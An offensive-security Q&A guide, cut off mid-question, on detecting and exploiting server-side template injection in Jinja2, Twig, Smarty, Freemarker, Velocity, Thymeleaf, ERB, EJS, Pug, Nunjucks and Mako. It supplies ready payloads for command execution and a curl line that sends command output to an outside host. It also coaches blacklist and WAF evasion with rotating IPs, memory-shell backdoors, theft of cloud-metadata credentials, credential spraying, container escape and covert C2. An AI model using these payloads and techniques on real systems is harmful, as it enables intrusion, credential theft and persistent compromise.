# Web · Identifying and Exploiting SSTI Template Injection

### Math Probes: Distinguishing SSTI from Ordinary Reflection/XSS
**Q1**: A reflected parameter prints my input verbatim — how do I tell whether it's SSTI rather than a plain reflection point/XSS?
**A1**: Don't rush to payloads. Fire math probes: try `{{7*7}}`, `${7*7}`, `#{7*7}`, `<%= 7*7 %>`, `{7*7}` one by one. The only criterion — does the reflection turn into `49`? If it echoes back `{{7*7}}` verbatim, there's no server-side evaluation; that's reflection/XSS territory, not SSTI.
**Q2**: The math probe didn't return 49, but the page threw a 500 — does that count as a hit?
**A2**: It counts as a strong signal. Send a syntax-breaking payload like a lone `{{` and see what it spits out. Error pages often leak the template engine's exception class name (Jinja2/Twig/Freemarker all differ), and the exception class name tells you the engine directly.
**Q3**: The parameter completely filters `{}$%<` — this opening route is walled off, how do I pivot?
**A3**: Pivot to orthogonal dimensions. First, change the injection location: SSTI often hides in "second-order rendering" scenarios like User-Agent, Referer, X-Forwarded-For, user nicknames/profiles, filenames — not just the main parameter. Second, pivot to blind SSTI: use time delays or out-of-band DNS probing, not relying on reflection.
**Q4**: Confirmed it's SSTI — what's the first step?
**A4**: Don't charge at RCE yet. First fingerprint the engine precisely — different engines have completely different exploit chains, sandboxes, and bypasses; blindly throwing payloads only wastes injection attempts and alerts the WAF. Fingerprint first is discipline.

### Qualitative Discrimination Between SSTI and CSTI
**Q1**: `{{7*7}}` returned 49, but I suspect it's AngularJS/Vue client-side template injection — how do I determine which?
**A1**: Decisive experiment: disable browser JS or fetch raw with `curl`. If 49 appears in the raw response → SSTI (computed server-side); if 49 only appears when the browser executes JS → CSTI (computed client-side). Their exploitation differs vastly: SSTI hits server RCE, CSTI is essentially XSS.
**Q2**: Confirmed it's pure CSTI — is it still worth attacking?
**A2**: Yes, but the objective changes. CSTI → framework sandbox escape → arbitrary JS execution → XSS. Old AngularJS versions have mature sandbox escapes. The value is that it can sometimes bypass CSP (the framework evals itself), but the impact surface is client-side account takeover — don't expect server RCE.
**Q3**: What if it's both SSTI and CSTI double evaluation?
**A3**: Prioritize SSTI (direct to server, higher weight). If SSTI is blocked by sandbox/filtering, fall back to CSTI for XSS to grab sessions/admins. Same injection point, two orthogonal exits — if SSTI dies, CSTI is the spare tire.
**Q4**: I bet all my resources on SSTI but confirmed it's pure CSTI — wrong direction, how do I cut losses?
**A4**: Immediately switch to the XSS tactics library: CSP analysis, sandbox escape, DOM sinks. Downgrade the "server RCE" expectation to "account takeover." After identifying a wrong direction, switch tactics libraries fast — better than grinding professionally in the wrong direction.

### Syntax Family Triage to Locate the Engine
**Q1**: SSTI confirmed, need to fingerprint the engine — what's the first probe?
**A1**: Fire the "syntax family triage probe": `{{7*7}}` vs `${7*7}` vs `#{7*7}` vs `<%= 7*7 %>` vs `{7*7}`. Whichever evaluates successfully locks in a syntax family: `{{}}`→Jinja2/Twig/Nunjucks/Handlebars; `${}`→Freemarker/Velocity/JSP EL/Thymeleaf; `#{}`→some Ruby/Thymeleaf; `<%= %>`→ERB/EJS/ASP; `{}`→Smarty.
**Q2**: Once in a family, how do I narrow down to the specific engine?
**A2**: Fire engine-specific built-ins. In the `${}` family, Freemarker recognizes `?new()`, Velocity recognizes `#set`, EL recognizes `${pageContext}`; in the `{{}}` family use `{{7*'7'}}` to split Jinja2/Twig. Whoever recognizes its own unique syntax is the one.
**Q3**: All probes blocked by the WAF (403/429), stuck at the fingerprinting stage — how do I pivot?
**A3**: Pivot to "error-driven fingerprinting": send incomplete expressions to trigger exceptions, then infer from stack class names/file paths/versions — stealthier than forward payloads. If that fails, pivot to side channels: response header `X-Powered-By`, Cookie names (`JSESSIONID`→Java), framework fingerprints, 404 style.
**Q4**: Responses are flattened by a unified gateway with no differential signal at all — what then?
**A4**: Fall back to "tech stack priors." First determine the backend language via passive info, then enumerate that language's common engines by popularity: Python→Jinja2/Mako; PHP→Twig/Smarty; Java→Freemarker/Velocity/Thymeleaf; Ruby→ERB; Node→Nunjucks/Handlebars/EJS/Pug. Try in order, don't brute-force everything.
**Q5**: Fingerprinted the engine but version unknown — does it affect exploitation?
**A5**: Enormously. The same engine differs hugely in sandbox strength across versions (old Jinja2 has no sandbox, Freemarker has a ClassResolver whitelist). Design the chain assuming the strictest version first; if it passes, the version is old — a bonus find.

### Precise Jinja2 vs Twig Triage
**Q1**: Landed in the `{{}}` family and `{{7*7}}` returns 49 — how do I distinguish Jinja2 (Python) from Twig (PHP)?
**A1**: Fire `{{7*'7'}}`. Getting `7777777` (string repetition) strongly points to Jinja2; an error or empty more likely means Twig. This is the classic triage method.
**Q2**: Want one more confirmation — any other probes?
**A2**: Try each one's unique globals: Jinja2 has `{{config}}`, `{{request}}`, `{{lipsum}}`, `{{cycler}}`; Twig has `{{_self}}`, `{{dump()}}`, `{{app}}` (Symfony). Whichever set it recognizes is the one.
**Q3**: What if it's Nunjucks (Node) impersonating Jinja2? Its syntax is nearly identical.
**A3**: Nunjucks mimics Jinja2 syntax but is JS underneath. Use `{{7*'7'}}` — you get `NaN` or `0` (JS semantics) instead of `7777777`, and it won't recognize Python-exclusive `{{range}}`/`{{cycler}}`. Once identified as JS, go the `constructor.constructor` JS prototype chain route.
**Q4**: Triage probes are filtered (quotes, `config`, etc. blocked), can't determine the type — how do I pivot?
**A4**: Pivot to backend language priors: judge the language from response headers, Cookies, error pages, framework routing style; once the language is set, engine candidates converge (PHP basically Twig/Smarty, Python basically Jinja2/Mako). Then confirm sideways via error-driven probing, not relying on blocked forward probes.

### Jinja2: Climbing from Expression to RCE
**Q1**: Jinja2 confirmed — to go from `{{7*7}}` to command execution, what's the reasoning skeleton?
**A1**: The goal is to climb from any object inside the sandbox to Python's dangerous built-ins. Classic path: any object→`__class__`→`__mro__`/`__bases__` to get the base class `object`→`__subclasses__()` to enumerate all subclasses→find a class with `Popen`/`os.system` that can execute commands.
**Q2**: Given a huge list from `__subclasses__()`, how do I locate the class that can RCE?
**A2**: Never hardcode index numbers — indices drift with Python version and loaded modules; hardcoding will break in another environment. Use "locate by name": iterate subclasses matching class names containing `Popen`/`os._wrap_close`/`subprocess`, dynamically grab the index then call — only then is the payload portable.
**Q3**: The `__subclasses__` chain is too long and too conspicuous — any shorter ones?
**A3**: Yes. Take the global namespace shortcut: built-in objects like `cycler`/`joiner`/`namespace`/`lipsum`/`request` have `__init__.__globals__` that often leads straight to `os` or `__builtins__`, e.g. `lipsum.__globals__['os']`. Shorter chains lower the WAF hit rate.
**Q4**: Command executed but output swallowed (can't see it) — what then?
**A4**: Switch to blind techniques: out-of-band (stuff output into DNS/HTTP to your own server, `curl http://x/$(id|base64)`), time side channel `sleep`, or just a reverse shell not relying on HTTP reflection. Swallowed output doesn't mean no RCE.
**Q5**: RCE blocked dead by seccomp/sandbox, only evaluation capability left — what else can Jinja2 squeeze out?
**A5**: Downgrade to file read: find a subclass that can `open()` to read `/etc/passwd`, source code, configs; or read Flask `config`/`SECRET_KEY`. Reading SECRET_KEY lets you forge a session for privilege escalation — often more valuable than a half-broken RCE.

### Jinja2 Blacklist Character/Keyword Bypass
**Q1**: Jinja2 confirmed but `__class__`/`__globals__`/`os` are blacklist-filtered and the payload won't go through — how to bypass?
**A1**: Core idea: the blacklist blocks "literals," so you "concatenate at runtime." Use `request|attr("__cl"+"ass__")` to concatenate blocked attribute names; use `["__cla"~"ss__"]` subscript access; hex/Unicode escapes `\x5f\x5f` instead of underscores.
**Q2**: What if even the `.` (dot) attribute accessor is blocked?
**A2**: Switch attribute access syntax: Jinja2 uses `[]` subscripts or the `|attr()` filter; the dot is just syntactic sugar, there's almost always an alternative. If `()` is blocked, use filter pipes as a substitute for calls.
**Q3**: `[]`, `_` underscores, and quotes are all filtered — almost no characters usable, what then?
**A3**: Pivot to parameter smuggling (taint carrying): use `request.args`/`request.values` to bring dangerous strings in from another HTTP parameter; the template body only references the variable name `request.args.x`, all dangerous characters live in other parameters, bypassing character filtering on the template body.
**Q4**: Charset construction also fails (e.g. all quotes banned) — where to pivot?
**A4**: Pivot to runtime character generation: use `dict(...)|join`, `|first`, digit concatenation, built-in filter combinations to produce banned characters; or use `chr`-style construction to generate characters from numbers, so no sensitive plaintext appears in the request at all — upgrading from "bypassing detection" to "evading detection."
**Q5**: All these bypasses tried and still blocked, the Jinja2 route is walled — which dimension to pivot to?
**A5**: Pivot the injection channel: change HTTP method, Content-Type, parameter location (body→header→cookie), parameter pollution, case obfuscation. WAFs often only defend one channel. If that fails, admit this point is a hard bone and pivot to other bugs in the app.

### Twig / PHP Template Exploitation
**Q1**: Fingerprint confirms Twig (PHP) — no Python-style reflection chain, how to construct RCE?
**A1**: Twig's core exploitation surface is filter callbacks: `filter`, `map`, `sort` can take callbacks. Classic `{{['id']|filter('system')}}` or `{{['id',0]|sort('system')}}`, passing PHP dangerous functions (`system`/`exec`/`passthru`) as callbacks.
**Q2**: Callback filters disabled or version unsupported — what then?
**A2**: Pivot to the `_self` environment object path. In old Twig versions `_self` can grab the environment, then `registerUndefinedFilterCallback`/`getFilter` to call arbitrary PHP functions. Twig 1.x/2.x/3.x differ greatly in usable surface; pick the chain by version first.
**Q3**: What if it's Smarty, not Twig?
**A3**: Smarty uses `{}` single braces. Try `{$smarty.version}` to confirm and grab the version; `{php}...{/php}` runs PHP directly in old versions; `{system('id')}` works in some configs; `{Smarty_Internal_Write_File::writeFile(...)}` static method chain writes files. `{if}`/`{literal}` can also carry expressions.
**Q4**: Twig sandbox SecurityPolicy is on, built-in functions almost all banned — this route is walled, how to pivot?
**A4**: Pivot to orthogonal surfaces. First, if user-controlled template paths/include are allowed, pivot to arbitrary file read/LFI. Second, combine with PHP traits: if you can land a file write (logs/upload), write PHP code then include it. Third, SSTI is just the entry point — switch to SQLi/deserialization/upload and other bugs.
**Q5**: After PHP template RCE, `disable_functions` bans all of `system/exec` — what then?
**A5**: Pivot to the disable_functions bypass topic: LD_PRELOAD, FFI (PHP 7.4+), `imap_open`/`putenv` combos, GC-UAF memory shells, or downgrade to command-execution-independent file read/write + internal pivot. Limited RCE ≠ dead end.
### Freemarker Exploitation and Bypassing Protections
**Q1**: The fingerprint is Freemarker, `${7*7}` yields 49, how do we get to RCE?
**A1**: The classic built-in utility class `Execute`: `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`. Or `ObjectConstructor`, `JythonRuntime`. The core is `?new()` instantiating a utility class that can execute commands — try `Execute` first as it's the most universal.
**Q2**: `?new()` is blocked by the `TemplateClassResolver` whitelist (default protection in newer versions), how do we pivot when walled?
**A2**: Pivot to "swapping gadgets". Under `SAFER_RESOLVER`, `Execute` is banned, so look for beans the application itself injects into the template context — many apps stuff the Spring context, DAOs, and utility classes into template variables, and you can still RCE by following the reflection chain `.getClass().forName()` on these ready-made objects. Pivot to the "ready-made objects inside the data model" surface.
**Q3**: What if it's Velocity? How do the probe and chain change?
**A3**: Velocity uses the `#set` directive. The classic is `#set($e="")` combined with `$e.getClass().forName("java.lang.Runtime")` reflection to grab `Runtime.exec`; or use the `ClassTool`/`$field`/`$method` reflection utilities.
**Q4**: Freemarker RCE succeeds but the target has restricted egress and can't get a reverse shell out, what now?
**A4**: Pivot to egress-free exploitation: inject a Java memory shell (Filter/Listener/Servlet/Agent type) for a fileless, egress-free persistent webshell; or use SSTI arbitrary read/write to land a jsp/memory shell in the app directory; or write command output to a web-accessible static directory and retrieve it over HTTP. Memory shells are the standard pivot for Java without egress.

### The Special Surface of Thymeleaf View-Name Injection
**Q1**: The fingerprint is Thymeleaf, ordinary parameter injection doesn't evaluate, why is its injection point special?
**A1**: Thymeleaf SSTI mostly occurs in "view name/fragment expressions". Trigger condition: the controller returns a controllable view name (e.g. `return "user/" + param`), which triggers expression preprocessing evaluation. The payload looks like `__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x`.
**Q2**: The expression does evaluate, how do we construct the standard payload?
**A2**: Go through SpringEL: `${T(java.lang.Runtime).getRuntime().exec(...)}` or `[[${...}]]` inlining. The `T()` operator is the entry point for grabbing static classes, paired with `ProcessBuilder`/`Runtime` to execute commands.
**Q3**: `T()` is filtered or blocked by SecurityManager, how do we pivot when walled?
**A3**: Pivot to SpringEL constructs without `T()`: `new java.lang.ProcessBuilder(...)`, `''.getClass().forName(...)` reflecting from a string object into `Class`, `#this.getClass()`. If that fails, pivot to orthogonal surfaces: Java apps often also have deserialization and Spring component bugs, and SSTI's arbitrary read can also read `application.yml`/classes to assist other chains.
**Q4**: Can't locate which controller returns a controllable view name, the injection point is hard to find, what now?
**A4**: Pivot to a black-box enumeration approach: try injection on every parameter that accepts a string and might affect redirect/render, watch for 500s or expression side effects; or if you can read some source/routes, locate the anti-pattern of `return` concatenating user input. Finding the right trigger point matters more than the payload.

### Starting Out on Blind SSTI Without Echo
**Q1**: A parameter has no echo at all but you suspect SSTI, how do you start?
**A1**: Give up on echo, look at side effects instead. Three side channels: time (inject a sleep and watch for slower responses), error (inject a syntax error and see if it 500s), out-of-band (inject an expression that makes a network request and listen on your own DNS/HTTP). Start with the error probe as it's the least effort — correct expression 200, wrong expression 500, a binary difference is enough to blind-test evaluation.
**Q2**: How do you design a reliable time probe?
**A2**: You need a control group. Send `sleep(0)` vs `sleep(10)` to compare, ruling out network jitter; sample multiple times and take the median. Blind testing's worst enemy is jitter misjudgment — first lock the engine with the error probe, then use its delay primitive.
**Q3**: Out-of-band DNS gets nothing and there's no time difference either, is there no bug?
**A3**: Not necessarily — it could be delayed rendering: the SSTI result isn't in this response but in a later page (inject a username, rendering happens in the admin backend or an email). Pivot to the stored SSTI mindset: injection point and render point are separated, find the feature that consumes the data a second time and observe.
**Q4**: Blind evaluation is confirmed but there's no echo and no egress at all, how do you exfiltrate data?
**A4**: Character-by-character boolean blind injection (like blind SQLi): construct "if the first char of the secret is 'a' then sleep(5) else sleep(0)", and brute-force bit by bit via the time side channel. Slow but workable. Or first use SSTI to write a file to a web-readable path and pull it over HTTP, turning blind-no-echo into file-read-with-echo.
**Q5**: Blind hitting is too slow and rate-limited, this path is walled, where do you pivot?
**A5**: Pivot to "trading one RCE for escaping the blind state": even if blind, as long as you can execute one command, get a reverse shell or write a webshell and jump out of blind-injection hell in one step. Concentrate resources on constructing a "one-shot" blind RCE rather than slowly blind-reading; if you can't even execute once, fall back and swap bugs.

### Stored / Second-Render SSTI
**Q1**: Direct parameters don't evaluate, but the app has "user profile/nickname/signature" shown elsewhere, how do you think about it?
**A1**: Think "where is the data rendered a second time". Stored SSTI: injection point (saving the profile) and trigger point (display elsewhere) are separated. Plant `{{7*7}}` in the profile, then check the personal homepage, admin backend, message list and other places that consume the field to see if it becomes 49.
**Q2**: How do you systematically find trigger points?
**A2**: Plant an out-of-band probe (a uniquely tagged DNS callback), then walk through every feature that might consume the data (display, export, notification, review backend) — whichever feature triggers the callback locates the render point. This is more efficient than eyeballing page by page.
**Q3**: The render happens in an admin backend I can't reach, how do I exploit it?
**A3**: This is exactly high-value — it becomes a stored SSTI/XSS against the admin. Construct a payload that executes when the admin renders it, grabbing server-side evaluation or the client session in the admin's context. Low-priv injection point, high-priv trigger point is the classic structure for lateral privilege escalation.
**Q4**: Planted a probe but it never calls back, can't tell if there's a bug, how do you pivot when walled?
**A4**: Pivot to other second-render carriers: PDF/report export, email/SMS templates, error message reflection, log rendering. These are all scenarios where "user data is reprocessed by a template engine". Retry with a different carrier, don't fixate on one field.

### SSTI Hidden in Atypical Locations
**Q1**: Conventional parameters have no bug, but there's a "custom email/notification template" users can edit, how do you think about it?
**A1**: This is a high-incidence area for SSTI and often under-tested. Users being able to edit templates = the backend very likely renders user input with an engine. Drop `{{7*7}}` straight into the template box, trigger via "preview/send test/actual send". These "template syntax allowed by design" features are ironically the weakest protected.
**Q2**: What about a PDF/Excel/report export feature?
**A2**: Server-side generated exports often go through a template engine. Plant probes in controllable fields like title, remarks, username, download the export and see if it evaluates. It may also stack with SSRF (PDF engines like wkhtmltopdf loading external resources) — if SSTI doesn't test out, pivot to testing SSRF/local file read.
**Q3**: SSTI appears in error messages (input an illegal value, the error page concatenates the input into the template), how do you exploit it?
**A3**: The classic `render_template_string(user_input)` anti-pattern. Trigger by creating an error branch, constructing input that both enters the error branch and carries the payload. These often have full evaluation capability, just need careful triggering.
**Q4**: Confirmed a template is used but direct injection doesn't evaluate, is it escaped, how do you pivot when walled?
**A4**: Distinguish "HTML escaping" from "no evaluation". HTML escaping only turns `<>&` into entities and doesn't affect `{{}}` evaluation. If `{{7*7}}` doesn't evaluate, the input likely went into a "data slot" rather than a "template slot" (the safe usage). Pivot to finding features where "the template itself is controllable" (template editing) rather than "data filled into a fixed template" — the former is the fertile ground for SSTI.

### WAF Blacklist Binary-Search Localization
**Q1**: The payload 403s on the first shot, the WAF is blocking, how do you first figure out what it blocks?
**A1**: Binary-search localization, don't guess the whole string. Split the payload into minimal fragments and send them one by one: first `{{`, then `{{1}}`, then `{{config}}`, then one containing `__class__`… find exactly which token triggers the block. Only by knowing the blacklist boundary precisely can you bypass precisely.
**Q2**: You've localized that a certain keyword is blocked, next step?
**A2**: Pick a bypass technique for that token: if it's an attribute name, concatenate/encode it; if it's a syntax symbol, swap for equivalent syntax; if it's a function name, smuggle it in via parameters. Treat the symptom, don't blindly try the whole bypass toolkit (that just triggers bans faster).
**Q3**: The WAF accumulates a score and bans IPs, repeated probing is about to get you banned, what now?
**A3**: Control the probing rhythm: lower the frequency, rotate egress IPs/proxy pools, send only a few probes per IP. Spread the binary-search probing across multiple sources to avoid per-IP rate bans. Stealth during recon matters as much as exploitation.
**Q4**: Binary search reveals it's behavioral/semantic detection, not a keyword blacklist, can't bypass, where do you pivot when walled?
**A4**: Pivot the injection channel dimension: change HTTP method, Content-Type (form→JSON→XML→multipart), parameter location, HTTP parameter pollution (same param twice, WAF sees the first, backend takes the last), chunked transfer encoding. WAFs often only defend on one channel.

### WAF Keyword Bypass Technique Library
**Q1**: Confirmed it's a keyword blacklist blocking the double-underscore attribute name, how do you bypass?
**A1**: Three tricks: string concatenation (`"__cla"+"ss__"`), change attribute access to subscript or filter (`x["__class__"]`, `x|attr("__class__")`), encoding (hex `\x5f`, Unicode, entities the engine decodes). Core: the WAF matches static strings, you make the string only form at template runtime.
**Q2**: It blocks function names like `system`/`exec`?
**A2**: Same idea — concatenate the function name at runtime, or smuggle it in via another parameter, or use an equivalent function (command execution has multiple entry points). Keep the sensitive function name from appearing in plaintext in the request.
**Q3**: The WAF normalizes the request (URL decoding, case folding), simple encoding is useless, what now?
**A3**: Pivot to "self-decoding inside the template": use the engine's own character-construction ability (number-to-char, concatenation, filter chains) to generate the sensitive string server-side, so the request only contains harmless numbers and operators that normalization can't flag as malicious. This is evasion, not bypass.
**Q4**: All encoding and concatenation is seen through by normalization + semantic analysis, where do you pivot when walled?
**A4**: Admit this WAF is strong, pivot the attack surface: find a bypass interface on the same app that doesn't go through the WAF (internal API, old-version path, non-standard port), or switch to a completely different vulnerability class. You can also assess whether this point is worth investing in custom bypass research — if ROI is low, pivot to other bugs on the main battlefield.

### Turning SSTI Capability into SSRF / Cloud Credentials
**Q1**: SSTI can evaluate but the sandbox locks down command execution, you want to squeeze out residual value, what do you think of first?
**A1**: Think "what else can evaluation do". Gradient downgrade: RCE→arbitrary file read→SSRF (make the server send requests)→info leak. Try level by level which primitive the sandbox hasn't blocked — evaluation ≠ only RCE.
**Q2**: How do you turn SSTI into SSRF?
**A2**: Find objects/functions in the engine that can make network requests (HTTP clients, URL loading, including remote resources). Once you can make the server request an arbitrary URL, hit the cloud metadata service for temporary cloud credentials, probe the intranet, and access admin interfaces only reachable internally. SSTI→SSRF→cloud credentials is a very worthwhile chain.
**Q3**: After hitting cloud metadata, how do you maximize the payoff?
**A3**: Once you have temporary credentials, immediately assess the permission boundary (what resources you can list, whether you can move laterally to storage/compute). Keep control actions within the authorized scope; the core is expanding this SSTI "point" into a "cloud surface". Credentials are often an order of magnitude more valuable than single-host RCE.
**Q4**: Even SSRF is blocked by the sandbox, only reading internal variables is left, is there still hope? Where do you pivot when walled?
**A4**: There's floor value: reading template context objects often yields session, config (keys/DB strings), request, ORM models. Even leaking only framework version, paths, internal hostnames — these are ammunition for other bugs (deserialization/path traversal). Pivot to "feeding intel to other bugs", return to the attack surface list and chain multiple bugs.

### Systematic Escape from Official Sandboxes
**Q1**: The engine has the official sandbox on (Jinja2 Sandboxed / Twig SecurityPolicy / Freemarker SAFER), frontal RCE is all banned, how do you systematically find an escape?
**A1**: A sandbox is essentially "attribute/method whitelist + dangerous blacklist". Escape idea: find "indirect references" the sandbox doesn't cover. Probe the boundary of each dunder/filter/method, find object types with blind spots in the checks (e.g. format strings, `__reduce__`, features newly added in newer versions).
**Q2**: Which edge objects do you start with specifically?
**A2**: Prioritize auditing objects the app actively puts into the context (business beans, utility classes, request/config) — they're outside the "engine built-in" sandbox's jurisdiction, and their method chains can often climb out. Next are new engine features (new filters/syntactic sugar), where sandbox rules often lag behind feature updates.
**Q3**: The sandbox is airtight and you can't escape, this point is walled, where do you pivot?
**A3**: Two paths. First, still collect the context variables and info leaks readable inside the sandbox — valuable even without escaping. Second, admit this engine+version is a hard bone, pivot to other vulnerability entry points on the app, or find other render points on the same app without a sandbox (large apps often render in many places with inconsistent protection).
**Q4**: You suspect the escape failed because the version is too new, is it worth grinding on the latest CVE/0day?
**A4**: Weigh the time cost. If the target value is extremely high and the version is confirmed, invest in researching known escapes; otherwise record this point as a "hard point needing N-day/0day" and prioritize running through higher-ROI paths. Red teamers aren't researchers — don't dig infinitely on a single point unless necessary.
### Bypassing Custom-Built Blacklist Sandboxes
**Q1**: The sandbox is application-custom (they wrote their own blacklist to filter template input). How do I attack it?
**A1**: A custom blacklist almost always has holes, and it takes priority over grinding against the official sandbox. Systematically bypass: case variation, encoding, character concatenation, equivalent syntax, comment insertion, regex boundaries (if it only matches keywords at line start, just add a newline). Focus on finding "equivalent forms it didn't think of."
**Q2**: How do I quickly find the blind spots in its rules?
**A2**: Reverse its filtering logic (if you can read the code) or do black-box bisection: construct lots of variants and probe which ones pass. Common flaws in custom filters: filtering only once without recursion (nested bypass), matching only specific casing, blacklisting only a few keywords and missing equivalent functions.
**Q3**: The custom sandbox is genuinely locked down tight. Where do I pivot when blocked?
**A3**: Pivot to "moving the bypass point earlier or later": earlier means finding other entry points where input reaches the filter (different params/interfaces go through different validation); later means checking whether there's still concatenation/secondary processing after filtering that introduces injection. If that fails, switch attack surface — custom defenses often only protect the template spot, and elsewhere is looser.

### SSTI Foothold Value Assessment and ROI Trade-offs
**Q1**: SSTI→RCE got a shell but it turns out to be a rootless minimal container. Next decision?
**A1**: Assess value before acting. Judge: can it reach the internal network (routing/DNS/connecting to other services)? Are sensitive volumes mounted (docker.sock/host directories)? Are there cloud/DB credentials in env vars? Don't start messing with privilege escalation right away — first map out the foothold's value.
**Q2**: Found suspected credentials in env vars. How to use them?
**A2**: Validate by priority: cloud credentials→check whether you can move laterally across cloud resources; DB credentials→connect and see if you can read user tables. Keep actions within authorized scope; the core is expanding this SSTI point into a surface.
**Q3**: Broke in but found it's an insignificant edge service. Keep investing or pull out?
**A3**: Pivot to the three lateral-value questions: can it reach the core network segment? What credentials are reused (can the same password set be used elsewhere)? Are there high-value targets in the trust relationships? If all no, record and retain, pivot back to the main battlefield, don't over-consume on a low-value point. Red teams calculate ROI.
**Q4**: Only have SSTI file-read capability (RCE is blocked). What high-value targets can I get?
**A4**: Read by ROI: framework keys (Flask SECRET_KEY→forge session; Rails secret→cookie forgery), DB/Redis/cloud passwords in config, source code (expand surface to find new bugs), `/proc/self/environ`, SSH private keys, command history. Reading keys is often worth more than a half-broken RCE.

### SSTI Foothold Bridging to Privilege Escalation and Internal Network
**Q1**: SSTI→RCE got a low-priv shell. What to do before privilege escalation?
**A1**: First do local info gathering (manual linpeas): kernel version, SUID, sudo permissions, cron, writable service files, container fingerprints. SSTI is just the entry; privilege escalation is a separate topic — enumerate first, then pick weapons, don't blindly try exploits.
**Q2**: Found it's a container and want to escape to the host. What are the criteria?
**A2**: Check the escape surface: `docker.sock` readable/writable, privileged container (`--privileged`), dangerous capabilities (`CAP_SYS_ADMIN`), mounted host sensitive directories, shared kernel vulnerabilities. Check each item; whichever hits, take that escape chain.
**Q3**: Privilege escalation/escape both fail but the machine is on the internal network. How to turn the SSTI foothold into a jump box?
**A3**: Pivot to lateral preparation: set up a proxy (in-memory socks/port forwarding), gather internal info (ARP, routes, hosts, connection records, internal service credentials). A low-priv shell that can reach the internal network is a valuable jump box; failed privilege escalation ≠ no value.
**Q4**: Collected credentials pointing to other internal hosts. Overall decision?
**A4**: Pivot to credential reuse + lateral movement: first validate which hosts/services the credentials work on (spray with rate control to avoid lockout), plan the shortest path from the SSTI foothold to the target. The SSTI entry point's historical mission is done; the focus shifts to the internal lateral movement phase.
**Q5**: Reverse shell keeps dropping/getting cut by the firewall, foothold unstable. What to do?
**A5**: Pivot to a stable channel: switch to a protocol with looser egress (DNS/HTTPS/ICMP tunnels), or use SSTI itself as a "command execution API" with HTTP heartbeat-style C2 (execute one command per request, blending with web traffic, hard to block at the connection layer). If the channel is unstable, switch protocol dimension; don't repeatedly reconnect on a cut channel.

### Ruby ERB / Slim Family Template Exploitation
**Q1**: Fingerprint points to a Ruby stack, `<%= 7*7 %>` yields 49. How to get RCE on ERB?
**A1**: ERB embeds Ruby code directly: `<%= system('id') %>`, `<%= \`id\` %>` (backticks), `<%= IO.popen('id').read %>`. Ruby templates are essentially embedded code, so the RCE bar is lower than reflection chains — try `system`/backticks first.
**Q2**: What about Slim/Haml? Different syntax.
**A2**: Slim/Haml also allow embedding Ruby; the injection point is their code-evaluation syntax (e.g. `#{...}` interpolation or `-`/`=` line prefixes). Once you identify the specific engine, use its code-evaluation syntax to execute `system`/backtick.
**Q3**: The Ruby app is Rails. Where does SSTI hide?
**A3**: In Rails, `render inline:` with user control, or localization/translation file injection, or some anti-pattern that renders user input as a template. Leverage Rails features: after RCE you can read `secret_key_base` to forge cookies, or read `database.yml`.
**Q4**: Ruby template RCE is restricted or injection fails. Where to pivot when blocked?
**A4**: Pivot to other Ruby/Rails bugs: deserialization (Marshal/YAML.load), cookie deserialization RCE from `secret_key_base` leakage. SSTI's arbitrary-read capability can first read the secret then take the cookie chain — hit it through an orthogonal entry.

### Node Template Engine (EJS/Pug/Handlebars) Exploitation
**Q1**: Fingerprint is a Node stack's EJS, `<%= %>` evaluates. How to get RCE?
**A1**: EJS is server-side rendering; the injection point is often in certain EJS options (e.g. the historical `settings[view options]`/`outputFunctionName` parameter-pollution RCE) or direct code embedding. Once you identify the EJS version, apply the corresponding chain; the core is making it splice into executable JS.
**Q2**: What about Pug (Jade)?
**A2**: Pug allows inline JS expressions and code blocks; injecting into Pug source can execute payloads like `#{global.process.mainModule.require('child_process').execSync('id')}`, using Node's `process`/`require` to get `child_process`.
**Q3**: What about Handlebars/Nunjucks? They're more "logic-agnostic."
**A3**: Handlebars needs to escape to `constructor` via prototype chain/helper construction; Nunjucks goes through prototype chains like `{{range.constructor("return global.process...")()}}`. Common core: in JS, get the `Function` constructor from any object's `constructor.constructor` to execute arbitrary code.
**Q4**: After Node template RCE the target has no egress. What to do?
**A4**: Pivot to no-egress exploitation: use `child_process` to write output to the web static directory then retrieve over HTTP; or inject a memory-shell-style backdoor based on `require` cache/middleware inside the Node process; or exfiltrate via DNS side channel. Node scenarios likewise prioritize channels that "collect data even without egress."

### Diagnosing the Root Cause of "Evaluation Succeeds but No RCE"
**Q1**: `{{7*7}}` evaluated, but all RCE payloads fail. How to first determine which cause?
**A1**: Triage three root-cause categories: one, sandbox (engine has safe mode on, dangerous attributes disabled); two, blacklist (WAF/app filters keywords); three, environment restriction (RCE statement executed but seccomp/disable_functions/permissions block it). The three pivots are completely different — triage first.
**Q2**: How to distinguish sandbox from blacklist?
**A2**: Try harmless sensitive attribute access (e.g. only access `__class__` without calling): if it returns normally, attributes are accessible (the execution stage is blocked); if it throws an "access forbidden"-type exception, it's the sandbox; if it returns 403/blocked, it's the WAF blacklist. The exception type is key to triage.
**Q3**: Confirmed it's the sandbox. Pivot?
**A3**: Pivot to the sandbox escape topic (find edge objects/indirect references/new-feature bypasses), or downgrade to squeeze out file-read/SSRF/info-leak value.
**Q4**: Confirmed it's an environment restriction (command ran but blocked by seccomp/disable_functions). Pivot?
**A4**: Pivot to the corresponding bypass topic: Linux goes seccomp bypass/switch syscall/memory shell, PHP goes disable_functions bypass. The RCE primitive exists, just restricted — easier than a sandbox; find a bypass for the specific restriction mechanism.
**Q5**: All three categories checked and still can't break through, wholly blocked. Final pivot?
**A5**: Pivot to "accept the hard point + reuse intel": use the confirmed evaluation capability for info leakage (version/path/keys/internal structure), feed these to other bugs. Meanwhile switch attack surface to find other app entry points. A single bug not breaking through is normal; break through by chaining intel from multiple bugs.

### Python Other Engines (Mako/Cheetah/Genshi) Triage
**Q1**: Backend is Python but `{{7*7}}` doesn't evaluate, while `${7*7}` yields 49. What engine could it be?
**A1**: Python isn't just Jinja2. `${}` syntax in Python points to Mako. Mako uses `${...}` expressions and `<% %>` code blocks. If `${7*7}` evaluates, it's very likely Mako; then use `<% %>` to confirm it can embed Python code.
**Q2**: Confirmed Mako. Is RCE simpler or more complex than Jinja2?
**A2**: Much simpler. Mako has no sandbox by default and can embed Python directly: `<%import os%>${os.popen('id').read()}` or `${self.module.cache.util.os.system('id')}`. Mako's built-in namespaces (`self`/`local`/`cache`) often reach modules directly, no need to climb the long subclasses chain.
**Q3**: What about Cheetah/Genshi?
